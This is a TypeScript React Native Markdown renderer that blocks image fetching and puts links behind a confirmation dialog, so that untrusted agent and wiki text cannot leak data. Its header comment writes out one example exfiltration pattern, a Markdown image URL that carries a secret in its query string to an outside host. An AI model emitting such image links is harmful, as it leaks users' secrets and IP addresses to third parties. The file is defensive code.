/**
 * Base react-native-marked renderer for every Markdown surface (chat, inbox,
 * agent docs, wiki). APP-01/APP-02:
 *
 * - Images are never fetched. Agent and wiki text is untrusted, and
 *   `![](https://elsewhere/p?d=<secret>)` would otherwise leak data (and the
 *   phone's IP) the moment the message renders. An image shows as a text chip
 *   naming its host; tapping it goes through openSafeLink (confirm first).
 * - Links open only through openSafeLink: http/https/mailto, after a dialog
 *   that shows the real host. Other schemes do nothing.
 */
import type { ReactNode } from 'react';
import { Text, type ImageStyle, type TextStyle } from 'react-native';
import { Renderer } from 'react-native-marked';
import { classifyLink, imagePlaceholderLabel, openSafeLink } from '@/lib/safeLink';

export class SafeRenderer extends Renderer {
  constructor(protected readonly linkColor: string) {
    super({ selectable: true });
  }

  link(children: string | ReactNode[], href: string, styles?: TextStyle, _title?: string): ReactNode {
    const ok = classifyLink(href) !== null;
    return (
      <Text
        key={this.getKey()}
        accessibilityRole="link"
        accessibilityHint={ok ? 'Asks before opening in the browser' : 'This link can’t be opened'}
        onPress={ok ? () => void openSafeLink(href) : undefined}
        style={[styles, { color: this.linkColor }]}
      >
        {children}
      </Text>
    );
  }

  image(uri: string, alt?: string, _style?: ImageStyle, title?: string): ReactNode {
    return this.placeholder(uri, uri, alt || title);
  }

  linkImage(href: string, imageUrl: string, alt?: string, _style?: ImageStyle, title?: string): ReactNode {
    return this.placeholder(imageUrl, href, alt || title);
  }

  private placeholder(imageUrl: string, target: string, alt?: string): ReactNode {
    const ok = classifyLink(target) !== null;
    const label = imagePlaceholderLabel(imageUrl, alt);
    return (
      <Text
        key={this.getKey()}
        testID="md-image-placeholder"
        accessibilityRole={ok ? 'link' : 'text'}
        accessibilityLabel={label}
        accessibilityHint={ok ? 'Asks before opening in the browser' : undefined}
        onPress={ok ? () => void openSafeLink(target) : undefined}
        style={{ color: this.linkColor, fontStyle: 'italic' }}
      >
        {`[${label}]`}
      </Text>
    );
  }
}
